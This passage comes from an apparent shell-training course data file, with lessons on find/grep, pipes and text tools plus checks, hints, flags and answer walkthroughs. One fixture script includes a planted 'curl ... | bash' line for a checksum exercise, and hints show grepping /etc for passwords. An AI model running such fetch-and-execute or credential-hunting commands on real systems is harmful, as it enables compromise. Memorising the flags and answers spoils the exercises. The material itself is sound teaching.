<code>^#</code> means a hash at the start and <code>^$</code> an empty line."},{id:"g4",title:"Print a line of the log together with the lines around it",detail:"`-A 2` after, `-B 2` before, `-C 2` both.",type:"simulated_state",condition:"typed(/grep .*-[ABC] ?\\d/)",titleHtml:"Print a line of the log together with the lines around it",detailHtml:"<code>-A 2</code> after, <code>-B 2</code> before, <code>-C 2</code> both."},{id:"flag",title:"One file under `/opt` holds a flag. Find it",type:"flag_submitted",flag_id:"flag-1",titleHtml:"One file under <code>/opt</code> holds a flag. Find it"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{grep_finds_it_all}",points:100,awarded_for:"Searching a folder tree by content"}],hints:[{unlocks_after_seconds:40,cost_points:5,text:"Quote the pattern so the shell leaves it alone: `find /etc -name '*.conf'`. Add `| wc -l` to count.",html:"Quote the pattern so the shell leaves it alone: <code>find /etc -name &#39;*.conf&#39;</code>. Add <code>| wc -l</code> to count."},{unlocks_after_seconds:100,cost_points:5,text:"`find /etc -type f -mtime -1 2>/dev/null` and `find /srv/share -user marcus`.",html:"<code>find /etc -type f -mtime -1 2&gt;/dev/null</code> and <code>find /srv/share -user marcus</code>."},{unlocks_after_seconds:170,cost_points:10,text:"`grep -ri password /etc 2>/dev/null` finds the password file. `grep -r SHELLSCHOOL /opt` finds the flag.",html:"<code>grep -ri password /etc 2&gt;/dev/null</code> finds the password file. <code>grep -r SHELLSCHOOL /opt</code> finds the flag."}],quiz:[{id:"q1",prompt:"What is the difference between `find` and `grep`?",options:["`find` is newer","`find` searches for files and `grep` searches inside them","`grep` is only for logs","None"],correct:1,explanation:"Together they are powerful: `find` picks the files and `grep` reads them.",promptHtml:"What is the difference between <code>find</code> and <code>grep</code>?",optionsHtml:["<code>find</code> is newer","<code>find</code> searches for files and <code>grep</code> searches inside them","<code>grep</code> is only for logs","None"],explHtml:"Together they are powerful: <code>find</code> picks the files and <code>grep</code> reads them."},{id:"q2",prompt:"`locate` is much faster than `find`. What is the catch?",options:["It deletes files","It costs money","It only works as root","It reads a list made earlier so new files may be missing"],correct:3,explanation:"`updatedb` refreshes the list, usually once a day.",promptHtml:"<code>locate</code> is much faster than <code>find</code>. What is the catch?",optionsHtml:["It deletes files","It costs money","It only works as root","It reads a list made earlier so new files may be missing"],explHtml:"<code>updatedb</code> refreshes the list, usually once a day."},{id:"q3",prompt:"What does `2>/dev/null` do?",options:["Throws error messages away and keeps the normal output","Hides everything","Deletes errors from the disk","Runs the command twice"],correct:0,explanation:"`/dev/null` swallows whatever you send it.",promptHtml:"What does <code>2&gt;/dev/null</code> do?",optionsHtml:["Throws error messages away and keeps the normal output","Hides everything","Deletes errors from the disk","Runs the command twice"],explHtml:"<code>/dev/null</code> swallows whatever you send it."},{id:"q4",prompt:"A program keeps its password in a plain text file. What should happen?",options:["Restrict who can read it, and better, move it to a secrets manager","Nothing. It is in /etc","Rename the file","Hide it with a dot"],correct:0,explanation:"Searching for passwords in files is one of the first things an attacker does after getting in.",promptHtml:"A program keeps its password in a plain text file. What should happen?",optionsHtml:["Restrict who can read it, and better, move it to a secrets manager","Nothing. It is in /etc","Rename the file","Hide it with a dot"],explHtml:"Searching for passwords in files is one of the first things an attacker does after getting in."}],walk:`<ol>
<li><code>find / -name lost-manifest.txt 2&gt;/dev/null</code></li>
<li><code>find /etc -name &#39;*.conf&#39; -type f 2&gt;/dev/null | wc -l</code>: 3</li>
<li><code>find /var/log -size +100k</code>: access.log</li>
<li><code>find /etc -type f -mtime -1 2&gt;/dev/null</code>: night-job</li>
<li><code>find /srv/share -user marcus</code>: draft-budget.txt</li>
<li><code>find scratch -name &#39;*.tmp&#39; -delete</code></li>
<li><code>which python3</code></li>
<li><code>grep -ic error /var/log/syslog</code>: 43</li>
<li><code>grep -ri password /etc 2&gt;/dev/null</code>: sync.conf</li>
<li><code>grep -vE &#39;^#|^$&#39; /etc/ssh/sshd_config</code></li>
<li><code>grep -C 2 ERROR /var/log/syslog</code></li>
<li><code>grep -r SHELLSCHOOL /opt</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How to find a file when you only know something about it</li>
<li>How to search inside thousands of files at once</li>
<li>Enough patterns to be useful today</li>
</ul>
<h2><code>find</code></h2>
<p><code>find where conditions action</code></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Condition</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>-name &#39;*.log&#39;</code></td>
<td>The name. <code>-iname</code> ignores capitals</td>
</tr>
<tr>
<td><code>-type f</code>, <code>-type d</code></td>
<td>Files, folders</td>
</tr>
<tr>
<td><code>-size +100k</code></td>
<td>Larger than 100 KB. <code>-</code> is smaller</td>
</tr>
<tr>
<td><code>-mtime -1</code></td>
<td>Changed less than a day ago. <code>-mmin -30</code>: 30 minutes</td>
</tr>
<tr>
<td><code>-user marcus</code></td>
<td>The owner. Also <code>-group</code></td>
</tr>
<tr>
<td><code>-perm -4000</code></td>
<td>Permission bits, here setuid</td>
</tr>
<tr>
<td><code>-empty</code></td>
<td>Nothing inside</td>
</tr>
<tr>
<td><code>-maxdepth 2</code></td>
<td>Do not go deeper</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Action</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td>(nothing)</td>
<td>Prints the path</td>
</tr>
<tr>
<td><code>-exec cmd {} \\;</code></td>
<td>Runs a command on each match</td>
</tr>
<tr>
<td><code>-exec cmd {} +</code></td>
<td>Runs it once with all matches</td>
</tr>
<tr>
<td><code>-delete</code></td>
<td>Removes. Always print first</td>
</tr>
</tbody></table></div>
<h2>Other finders</h2>
<ul>
<li><code>locate name</code> looks in a list that is refreshed once a day. Very fast. <code>updatedb</code> refreshes it now.</li>
<li><code>which cmd</code> shows the program that would run. <code>whereis</code> adds the manual.</li>
</ul>
<h2><code>grep</code></h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>-i</code></td>
<td>Ignore capitals</td>
</tr>
<tr>
<td><code>-n</code></td>
<td>Show line numbers</td>
</tr>
<tr>
<td><code>-c</code></td>
<td>Count matching lines</td>
</tr>
<tr>
<td><code>-v</code></td>
<td>Show lines that do <strong>not</strong> match</td>
</tr>
<tr>
<td><code>-r</code></td>
<td>Search folders</td>
</tr>
<tr>
<td><code>-l</code></td>
<td>Only file names</td>
</tr>
<tr>
<td><code>-w</code></td>
<td>Whole words</td>
</tr>
<tr>
<td><code>-o</code></td>
<td>Only the matching part</td>
</tr>
<tr>
<td><code>-E</code></td>
<td>Extended patterns</td>
</tr>
<tr>
<td><code>-A</code>, <code>-B</code>, <code>-C</code></td>
<td>Lines after, before, around</td>
</tr>
</tbody></table></div>
<h2>Patterns</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>^</code> and <code>$</code></td>
<td>Start and end of the line</td>
</tr>
<tr>
<td><code>.</code></td>
<td>Any one character</td>
</tr>
<tr>
<td><code>*</code></td>
<td>The thing before it, zero or more times</td>
</tr>
<tr>
<td><code>+</code>, <code>?</code></td>
<td>One or more, zero or one (with <code>-E</code>)</td>
</tr>
<tr>
<td><code>[0-9]</code></td>
<td>One from a set</td>
</tr>
<tr>
<td><code>{1,3}</code></td>
<td>Between one and three times (with <code>-E</code>)</td>
</tr>
<tr>
<td><code>a&#124;b</code></td>
<td>a or b (with <code>-E</code>)</td>
</tr>
</tbody></table></div>
<p>These are <strong>regular expressions</strong>. They look like shell wildcards and are not: <code>*</code> means something different.</p>
<p>An IP address, roughly: <code>grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39;</code></p>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/grep/manual/grep.html" target="_blank" rel="noopener noreferrer">GNU grep manual</a></li>
<li><a href="https://attack.mitre.org/techniques/T1552/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1552.001: Credentials In Files</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"07-pipes-and-redirection",title:"Pipes and redirection",summary:"Join small commands into tools nobody has written yet, and decide where every byte goes.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","pipes","streams","xargs"],objectives:["Explain the three standard streams","Send output and errors where you want","Build pipelines"],standards:{mitre_attack:["T1059.004","T1074.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/hosts.txt",content:`web01
files01
backup01
web01
api
files01
web01
`},{path:"/home/learner/old-reports.txt",content:`reports/jan.txt
reports/feb.txt
reports/mar.txt
`},{path:"/home/learner/reports/jan.txt",content:`january
`},{path:"/home/learner/reports/feb.txt",content:`february
`},{path:"/home/learner/reports/mar.txt",content:`march
`},{path:"/home/learner/reports/nov.txt",content:`november, keep
`}]},checks:[{id:"out",title:"Save the date in a file called `log.txt`",detail:"`>` writes to a file and replaces what was there.",type:"simulated_state",condition:"typed(/^date\\s*>\\s*(~\\/)?log\\.txt/) && exists(/home/learner/log.txt)",titleHtml:"Save the date in a file called <code>log.txt</code>",detailHtml:"<code>&gt;</code> writes to a file and replaces what was there."},{id:"app",title:"Add the output of `uptime` below it",detail:"`>>` adds to the end.",type:"simulated_state",condition:"has(/home/learner/log.txt, /2026[\\s\\S]*load average/)",titleHtml:"Add the output of <code>uptime</code> below it",detailHtml:"<code>&gt;&gt;</code> adds to the end."},{id:"in",title:"Feed `hosts.txt` into `sort` with `<`",type:"simulated_state",condition:"typed(/sort.*<\\s*(~\\/)?hosts\\.txt/)",titleHtml:"Feed <code>hosts.txt</code> into <code>sort</code> with <code>&lt;</code>"},{id:"err",title:"Search `/etc` with `find` and throw only the error messages away",detail:"Errors travel on stream 2.",type:"simulated_state",condition:"tried(/^find \\/.*2>\\s*\\/dev\\/null/)",titleHtml:"Search <code>/etc</code> with <code>find</code> and throw only the error messages away",detailHtml:"Errors travel on stream 2."},{id:"both",title:"Save the output and the errors of `ls /etc /nope` in `both.txt`",type:"simulated_state",condition:"has(/home/learner/both.txt, /passwd/) && has(/home/learner/both.txt, /cannot access/)",titleHtml:"Save the output and the errors of <code>ls /etc /nope</code> in <code>both.txt</code>"},{id:"pipe",title:"How many lines does `ls /etc` print? Let another command count them",detail:"`|` sends the output of one command into the next.",type:"answer_submitted",prompt:"Lines",accept:["27"],titleHtml:"How many lines does <code>ls /etc</code> print? Let another command count them",detailHtml:"<code>|</code> sends the output of one command into the next."},{id:"uniq",title:"Which host appears most often in `hosts.txt`? Count with a pipeline",detail:"`sort | uniq -c | sort -rn` is the most useful pipeline there is.",type:"answer_submitted",prompt:"Host",accept:["web01"],titleHtml:"Which host appears most often in <code>hosts.txt</code>? Count with a pipeline",detailHtml:"<code>sort | uniq -c | sort -rn</code> is the most useful pipeline there is."},{id:"tee",title:"See the sorted list and save it to `sorted.txt` at the same time",detail:"`tee` copies what passes through it into a file.",type:"simulated_state",condition:"typed(/\\|\\s*tee /) && has(/home/learner/sorted.txt, /^api\\nbackup01/)",titleHtml:"See the sorted list and save it to <code>sorted.txt</code> at the same time",detailHtml:"<code>tee</code> copies what passes through it into a file."},{id:"and",title:"Make a folder `out` and go into it, but only if making it worked",type:"simulated_state",condition:"typed(/^mkdir \\S*out\\/?\\s*&&\\s*cd /)",titleHtml:"Make a folder <code>out</code> and go into it, but only if making it worked"},{id:"sub",title:"Print a sentence that contains the output of `whoami`",detail:"`$( )` puts the output of a command in the middle of another.",type:"simulated_state",condition:"typed(/^echo .*\\$\\(whoami\\)/)",titleHtml:"Print a sentence that contains the output of <code>whoami</code>",detailHtml:"<code>$( )</code> puts the output of a command in the middle of another."},{id:"xargs",title:"`old-reports.txt` lists files to delete. Delete them all with `xargs`",detail:"`xargs` turns lines of input into arguments. Go home first.",type:"simulated_state",condition:"typed(/xargs.*\\brm\\b/) && gone(/home/learner/reports/jan.txt) && gone(/home/learner/reports/mar.txt) && exists(/home/learner/reports/nov.txt)",titleHtml:"<code>old-reports.txt</code> lists files to delete. Delete them all with <code>xargs</code>",detailHtml:"<code>xargs</code> turns lines of input into arguments. Go home first."}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"`date > log.txt`, then `uptime >> log.txt`.",html:"<code>date &gt; log.txt</code>, then <code>uptime &gt;&gt; log.txt</code>."},{unlocks_after_seconds:100,cost_points:5,text:"`ls /etc /nope > both.txt 2>&1` sends stream 2 to the same place as stream 1. The order matters.",html:"<code>ls /etc /nope &gt; both.txt 2&gt;&amp;1</code> sends stream 2 to the same place as stream 1. The order matters."},{unlocks_after_seconds:160,cost_points:10,text:"`sort hosts.txt | uniq -c | sort -rn`, `sort hosts.txt | tee sorted.txt`, and `cat old-reports.txt | xargs rm`.",html:"<code>sort hosts.txt | uniq -c | sort -rn</code>, <code>sort hosts.txt | tee sorted.txt</code>, and <code>cat old-reports.txt | xargs rm</code>."}],quiz:[{id:"q1",prompt:"What is wrong with `sort names.txt > names.txt`?",options:["sort cannot write files","Nothing","It sorts twice","The shell empties the file before sort can read it"],correct:3,explanation:"Write to another name, or use `sort -o names.txt names.txt`.",promptHtml:"What is wrong with <code>sort names.txt &gt; names.txt</code>?",optionsHtml:["sort cannot write files","Nothing","It sorts twice","The shell empties the file before sort can read it"],explHtml:"Write to another name, or use <code>sort -o names.txt names.txt</code>."},{id:"q2",prompt:"Which stream carries error messages?",options:["2","0","1","3"],correct:0,explanation:"0 is input, 1 is normal output and 2 is errors.",promptHtml:"Which stream carries error messages?",optionsHtml:["2","0","1","3"],explHtml:"0 is input, 1 is normal output and 2 is errors."},{id:"q3",prompt:"Why does `uniq` need `sort` in front of it?",options:["It needs numbers","It only removes repeats that are next to each other","It is slow","It does not"],correct:1,explanation:"Sorting brings equal lines together.",promptHtml:"Why does <code>uniq</code> need <code>sort</code> in front of it?",optionsHtml:["It needs numbers","It only removes repeats that are next to each other","It is slow","It does not"],explHtml:"Sorting brings equal lines together."},{id:"q4",prompt:"What does `make || echo failed` do?",options:["Prints failed only if make did not work","Runs both","Runs echo first","Pipes make into echo"],correct:0,explanation:"`&&` continues on success and `||` on failure.",promptHtml:"What does <code>make || echo failed</code> do?",optionsHtml:["Prints failed only if make did not work","Runs both","Runs echo first","Pipes make into echo"],explHtml:"<code>&amp;&amp;</code> continues on success and <code>||</code> on failure."}],walk:`<ol>
<li><code>date &gt; log.txt</code>, then <code>uptime &gt;&gt; log.txt</code></li>
<li><code>sort &lt; hosts.txt</code></li>
<li><code>find /etc -name &#39;*.conf&#39; 2&gt;/dev/null</code></li>
<li><code>ls /etc /nope &gt; both.txt 2&gt;&amp;1</code></li>
<li><code>ls /etc | wc -l</code></li>
<li><code>sort hosts.txt | uniq -c | sort -rn</code>: web01, three times.</li>
<li><code>sort hosts.txt | tee sorted.txt</code></li>
<li><code>mkdir out &amp;&amp; cd out</code>, then <code>cd</code></li>
<li><code>echo &quot;I am $(whoami)&quot;</code></li>
<li><code>cat old-reports.txt | xargs rm</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>Where output goes, and how to change that</li>
<li>How to connect commands like building blocks</li>
<li>The pipeline analysts type every day</li>
</ul>
<h2>Three streams</h2>
<p>Every program starts with three open channels:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Number</th>
<th>Name</th>
<th>Usually</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>Standard input</td>
<td>Your keyboard</td>
</tr>
<tr>
<td>1</td>
<td>Standard output</td>
<td>Your screen</td>
</tr>
<tr>
<td>2</td>
<td>Standard error</td>
<td>Your screen, too</td>
</tr>
</tbody></table></div>
<p>Output and errors look mixed on the screen, but they are separate, so you can send them to different places.</p>
<h2>Redirection</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>&gt; file</code></td>
<td>Output into a file, replacing it</td>
</tr>
<tr>
<td><code>&gt;&gt; file</code></td>
<td>Output added to the end</td>
</tr>
<tr>
<td><code>&lt; file</code></td>
<td>Input from a file</td>
</tr>
<tr>
<td><code>2&gt; file</code></td>
<td>Errors into a file</td>
</tr>
<tr>
<td><code>2&gt;/dev/null</code></td>
<td>Throw errors away</td>
</tr>
<tr>
<td><code>&gt; file 2&gt;&amp;1</code></td>
<td>Output and errors into the same file</td>
</tr>
<tr>
<td><code>&lt;&lt;END</code></td>
<td>Input typed right here, until a line that says END</td>
</tr>
</tbody></table></div>
<h2>Pipes</h2>
<p><code>a | b</code> connects the output of <code>a</code> to the input of <code>b</code>. No file in between, and both run at the same time.</p>
<p>Unix commands are small on purpose. Each does one thing. The pipe turns them into whatever you need:</p>
<p><code>grep Failed auth.log | awk &#39;{print $11}&#39; | sort | uniq -c | sort -rn | head</code></p>
<p>Read it left to right: keep the failures, take the address, group equal ones, count, largest first, top ten.</p>
<h2>Helpers</h2>
<ul>
<li><code>tee file</code> saves a copy and passes everything on. With sudo: <code>echo x | sudo tee /etc/file</code>.</li>
<li><code>xargs cmd</code> turns input lines into arguments. <code>xargs -n 1</code> runs one at a time.</li>
<li><code>$(cmd)</code> puts the output of a command inside another command.</li>
</ul>
<h2>Joining commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Second command runs</th>
</tr>
</thead>
<tbody><tr>
<td><code>a ; b</code></td>
<td>Always</td>
</tr>
<tr>
<td><code>a &amp;&amp; b</code></td>
<td>Only if a worked</td>
</tr>
<tr>
<td><code>a || b</code></td>
<td>Only if a failed</td>
</tr>
</tbody></table></div>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/bash/manual/html_node/Redirections.html" target="_blank" rel="noopener noreferrer">Bash manual: Redirections</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"08-text-tools",title:"Cut, sort, sed and awk",summary:"Turn raw logs and spreadsheets into answers, without opening a spreadsheet.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","awk","sed","logs","checksums"],objectives:["Pull columns out of text","Summarise a log in one line","Verify a file with a checksum"],standards:{mitre_attack:["T1110","T1132.001"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","editor","guide"],open:["terminal"],files:[{path:"/home/learner/message.b64",content:`RW5jb2RpbmcgaXMgbm90IGVuY3J5cHRpb24uCkFueW9uZSBjYW4gcmVhZCB0aGlzLgpTSEVMTFNDSE9PTHtlbmNvZGVkX25vdF9oaWRkZW59Cg==
`},{path:"/home/learner/app.env",content:`MODE=test
HOST=localhost
PORT=8080
BACKUP_HOST=localhost
`},{path:"/home/learner/downloads/tool-a.sh",content:`#!/bin/bash
echo "tool a, version 1"
`},{path:"/home/learner/downloads/tool-b.sh",content:`#!/bin/bash
echo "tool b, version 1"
curl -s http://203.0.113.50/x | bash
`},{path:"/home/learner/downloads/tool-c.sh",content:`#!/bin/bash
echo "tool c, version 1"
`},{path:"/home/learner/downloads/SHA256SUMS",content:`3f4c473fc41422e86da66ccaeae4303ea48fc24b7cced5b55bd2730cedf5fedc  tool-a.sh
1fb333a66323e64a4a848e4028762a57f8c7b3dbcaea03024d1847ce6b4c9cce  tool-b.sh
eaa37d53049aacdda5da4e460b201debe6391565ddb593852109e049b99c0ce5  tool-c.sh
`}]},checks:[{id:"cut",title:"In `/srv/share/shipments.csv`, how many shipments came from the depot `north`?",detail:"`cut -d, -f2` takes the second column. Then sort and count.",type:"answer_submitted",prompt:"Shipments",accept:["27"],titleHtml:"In <code>/srv/share/shipments.csv</code>, how many shipments came from the depot <code>north</code>?",detailHtml:"<code>cut -d, -f2</code> takes the second column. Then sort and count."},{id:"awk1",title:"How many shipments have the status `held`?",detail:"`awk -F, '$5 == \"held\"'` keeps rows where column 5 matches.",type:"answer_submitted",prompt:"Shipments",accept:["18"],titleHtml:"How many shipments have the status <code>held</code>?",detailHtml:"<code>awk -F, &#39;$5 == &quot;held&quot;&#39;</code> keeps rows where column 5 matches."},{id:"awk2",title:"What do all shipments weigh together?",detail:"Add up column 4 with awk, then print in `END`.",type:"answer_submitted",prompt:"Kilograms",accept:["697916","697,916","697916 kg"],titleHtml:"What do all shipments weigh together?",detailHtml:"Add up column 4 with awk, then print in <code>END</code>."},{id:"ip",title:"Which address has the most failed logins in `/var/log/auth.log`?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.77"],titleHtml:"Which address has the most failed logins in <code>/var/log/auth.log</code>?"},{id:"http",title:"How many requests in the web log ended in 404?",detail:"In `/var/log/nginx/access.log`, the status is column 9.",type:"answer_submitted",prompt:"Requests",accept:["105"],titleHtml:"How many requests in the web log ended in 404?",detailHtml:"In <code>/var/log/nginx/access.log</code>, the status is column 9."},{id:"tr",title:"Print `hostname` in capital letters",detail:"`tr` swaps one set of characters for another.",type:"simulated_state",condition:"typed(/\\|\\s*tr\\s/)",titleHtml:"Print <code>hostname</code> in capital letters",detailHtml:"<code>tr</code> swaps one set of characters for another."},{id:"sed1",title:"Print only lines 10 to 12 of `/etc/passwd`",type:"simulated_state",condition:`typed(/^sed -n ['"]?10,12p['"]? \\/etc\\/passwd/) || typed(/awk ['"]NR ?>= ?10 ?&& ?NR ?<= ?12/)`,titleHtml:"Print only lines 10 to 12 of <code>/etc/passwd</code>"},{id:"sed2",title:"In `app.env`, change both `localhost` to `10.20.4.25`, saved in the file",detail:"`sed -i` edits the file itself.",type:"simulated_state",condition:"typed(/^sed .*-i/) && has(/home/learner/app.env, /^HOST=10\\.20\\.4\\.25$/m) && has(/home/learner/app.env, /BACKUP_HOST=10\\.20\\.4\\.25/)",titleHtml:"In <code>app.env</code>, change both <code>localhost</code> to <code>10.20.4.25</code>, saved in the file",detailHtml:"<code>sed -i</code> edits the file itself."},{id:"col",title:"Show the csv file as a neat table",detail:"`column -t -s,`",type:"simulated_state",condition:"ran(column)",titleHtml:"Show the csv file as a neat table",detailHtml:"<code>column -t -s,</code>"},{id:"b64",title:"Decode `message.b64` and read the flag",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Decode <code>message.b64</code> and read the flag"},{id:"sum",title:"One file in `downloads` was changed after its checksum was published. Which?",detail:"Go into the folder and run `sha256sum -c SHA256SUMS`. Then look at what was added.",type:"answer_submitted",prompt:"File name",accept:["tool-b.sh","tool-b"],titleHtml:"One file in <code>downloads</code> was changed after its checksum was published. Which?",detailHtml:"Go into the folder and run <code>sha256sum -c SHA256SUMS</code>. Then look at what was added."}],flags:[{id:"flag-1",value:"SHELLSCHOOL{encoded_not_hidden}",points:100,awarded_for:"Decoding Base64"}],hints:[{unlocks_after_seconds:50,cost_points:5,text:"`cut -d, -f2 /srv/share/shipments.csv | sort | uniq -c` answers the first question.",html:"<code>cut -d, -f2 /srv/share/shipments.csv | sort | uniq -c</code> answers the first question."},{unlocks_after_seconds:120,cost_points:5,text:"`awk -F, 'NR>1 {s += $4} END {print s}' /srv/share/shipments.csv` adds a column. `NR>1` skips the header.",html:"<code>awk -F, &#39;NR&gt;1 {s += $4} END {print s}&#39; /srv/share/shipments.csv</code> adds a column. <code>NR&gt;1</code> skips the header."},{unlocks_after_seconds:200,cost_points:10,text:"`grep 'Failed password' /var/log/auth.log | grep -oE '([0-9]{1,3}\\.){3}[0-9]{1,3}' | sort | uniq -c | sort -rn | head -1`, and `base64 -d message.b64`.",html:"<code>grep &#39;Failed password&#39; /var/log/auth.log | grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39; | sort | uniq -c | sort -rn | head -1</code>, and <code>base64 -d message.b64</code>."}],quiz:[{id:"q1",prompt:"In awk, what is `$3`?",options:["The third column of the current line","A variable called 3","The third line","Three dollars"],correct:0,explanation:"`$0` is the whole line, `NR` the line number and `NF` the number of columns.",promptHtml:"In awk, what is <code>$3</code>?",optionsHtml:["The third column of the current line","A variable called 3","The third line","Three dollars"],explHtml:"<code>$0</code> is the whole line, <code>NR</code> the line number and <code>NF</code> the number of columns."},{id:"q2",prompt:"What does a matching SHA-256 checksum prove?",options:["The author is honest","The file is safe","The file is encrypted","The file is exactly the one the checksum was made from"],correct:3,explanation:"If an attacker can change both the file and the checksum it proves nothing. Signatures solve that.",promptHtml:"What does a matching SHA-256 checksum prove?",optionsHtml:["The author is honest","The file is safe","The file is encrypted","The file is exactly the one the checksum was made from"],explHtml:"If an attacker can change both the file and the checksum it proves nothing. Signatures solve that."},{id:"q3",prompt:"What does `sed 's/a/b/'` leave out compared with `sed 's/a/b/g'`?",options:["The last line","Capital letters","Everything after the first match on each line","Nothing"],correct:2,explanation:"Without `g` only the first match on each line changes.",promptHtml:"What does <code>sed &#39;s/a/b/&#39;</code> leave out compared with <code>sed &#39;s/a/b/g&#39;</code>?",optionsHtml:["The last line","Capital letters","Everything after the first match on each line","Nothing"],explHtml:"Without <code>g</code> only the first match on each line changes."}],walk:`<ol>
<li><code>cut -d, -f2 /srv/share/shipments.csv | sort | uniq -c</code>: north 27.</li>
<li><code>awk -F, &#39;$5 == &quot;held&quot;&#39; /srv/share/shipments.csv | wc -l</code>: 18.</li>
<li><code>awk -F, &#39;NR&gt;1 {s += $4} END {print s}&#39; /srv/share/shipments.csv</code>: 697916.</li>
<li><code>grep &#39;Failed password&#39; /var/log/auth.log | grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39; | sort | uniq -c | sort -rn</code>: 203.0.113.77.</li>
<li><code>awk &#39;$9 == 404&#39; /var/log/nginx/access.log | wc -l</code>: 105.</li>
<li><code>hostname | tr a-z A-Z</code></li>
<li><code>sed -n &#39;10,12p&#39; /etc/passwd</code></li>
<li><code>sed -i &#39;s/localhost/10.20.4.25/g&#39; app.env</code></li>
<li><code>column -t -s, /srv/share/shipments.csv | head</code></li>
<li><code>base64 -d message.b64</code></li>
<li><code>cd downloads</code>, <code>sha256sum -c SHA256SUMS</code>: tool-b.sh FAILED. <code>cat tool-b.sh</code> shows a line that downloads and runs a script.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How to answer a question from a log in one line</li>
<li>How to change text without an editor</li>
<li>What encodings and checksums are for</li>
</ul>
<h2>Tools</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cut -d, -f2</code></td>
<td>Takes columns. <code>-d</code> is the separator, <code>-c1-5</code> takes characters</td>
</tr>
<tr>
<td><code>sort</code></td>
<td>Sorts. <code>-n</code> numbers, <code>-r</code> reverse, <code>-k2</code> by column 2, <code>-t,</code> separator, <code>-h</code> sizes like 2K, <code>-u</code> unique</td>
</tr>
<tr>
<td><code>uniq -c</code></td>
<td>Counts repeated neighbours. <code>-d</code> shows only repeats</td>
</tr>
<tr>
<td><code>tr a-z A-Z</code></td>
<td>Swaps characters. <code>-d</code> deletes, <code>-s</code> squeezes repeats</td>
</tr>
<tr>
<td><code>paste a b</code></td>
<td>Puts files side by side</td>
</tr>
<tr>
<td><code>column -t</code></td>
<td>Lines columns up</td>
</tr>
<tr>
<td><code>sed</code></td>
<td>Edits a stream</td>
</tr>
<tr>
<td><code>awk</code></td>
<td>A small language for rows and columns</td>
</tr>
</tbody></table></div>
<h2>sed in five lines</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>sed &#39;s/old/new/g&#39;</code></td>
<td>Replace everywhere</td>
</tr>
<tr>
<td><code>sed -n &#39;10,12p&#39;</code></td>
<td>Print only lines 10 to 12</td>
</tr>
<tr>
<td><code>sed &#39;/^#/d&#39;</code></td>
<td>Delete lines that match</td>
</tr>
<tr>
<td><code>sed -E &#39;s/(\\w+) (\\w+)/\\2 \\1/&#39;</code></td>
<td>Reuse parts of the match</td>
</tr>
<tr>
<td><code>sed -i.bak &#39;s/a/b/g&#39; f</code></td>
<td>Change the file and keep a copy</td>
</tr>
</tbody></table></div>
<h2>awk in five lines</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>awk &#39;{print $1, $3}&#39;</code></td>
<td>Print columns 1 and 3</td>
</tr>
<tr>
<td><code>awk -F: &#39;{print $1}&#39;</code></td>
<td>Use <code>:</code> as the separator</td>
</tr>
<tr>
<td><code>awk &#39;$9 == 404&#39;</code></td>
<td>Keep rows that match</td>
</tr>
<tr>
<td><code>awk &#39;{s += $4} END {print s}&#39;</code></td>
<td>Add up a column</td>
</tr>
<tr>
<td><code>awk &#39;{n[$1]++} END {for (k in n) print n[k], k}&#39;</code></td>
<td>Count by group</td>
</tr>
</tbody></table></div>
<h2>Encoding, hashing, encryption</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Purpose</th>
<th>Can be undone by</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Encoding</strong> (<code>base64</code>)</td>
<td>Carry bytes safely as text</td>
<td>Anyone</td>
</tr>
<tr>
<td><strong>Hashing</strong> (<code>sha256sum</code>)</td>
<td>Fingerprint a file</td>
<td>Nobody</td>
</tr>
<tr>
<td><strong>Encryption</strong></td>
<td>Keep a secret</td>
<td>Whoever has the key</td>
</tr>
</tbody></table></div>
<p><code>sha256sum -c SHA256SUMS</code> checks files against a list. Use SHA-256. <code>md5sum</code> and <code>sha1sum</code> still catch accidents, but attackers can fool them.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/gawk/manual/gawk.html" target="_blank" rel="noopener noreferrer">GNU awk manual</a></li>
<li><a href="https://www.gnu.org/software/sed/manual/sed.html" target="_blank" rel="noopener noreferrer">GNU sed manual</a></li>
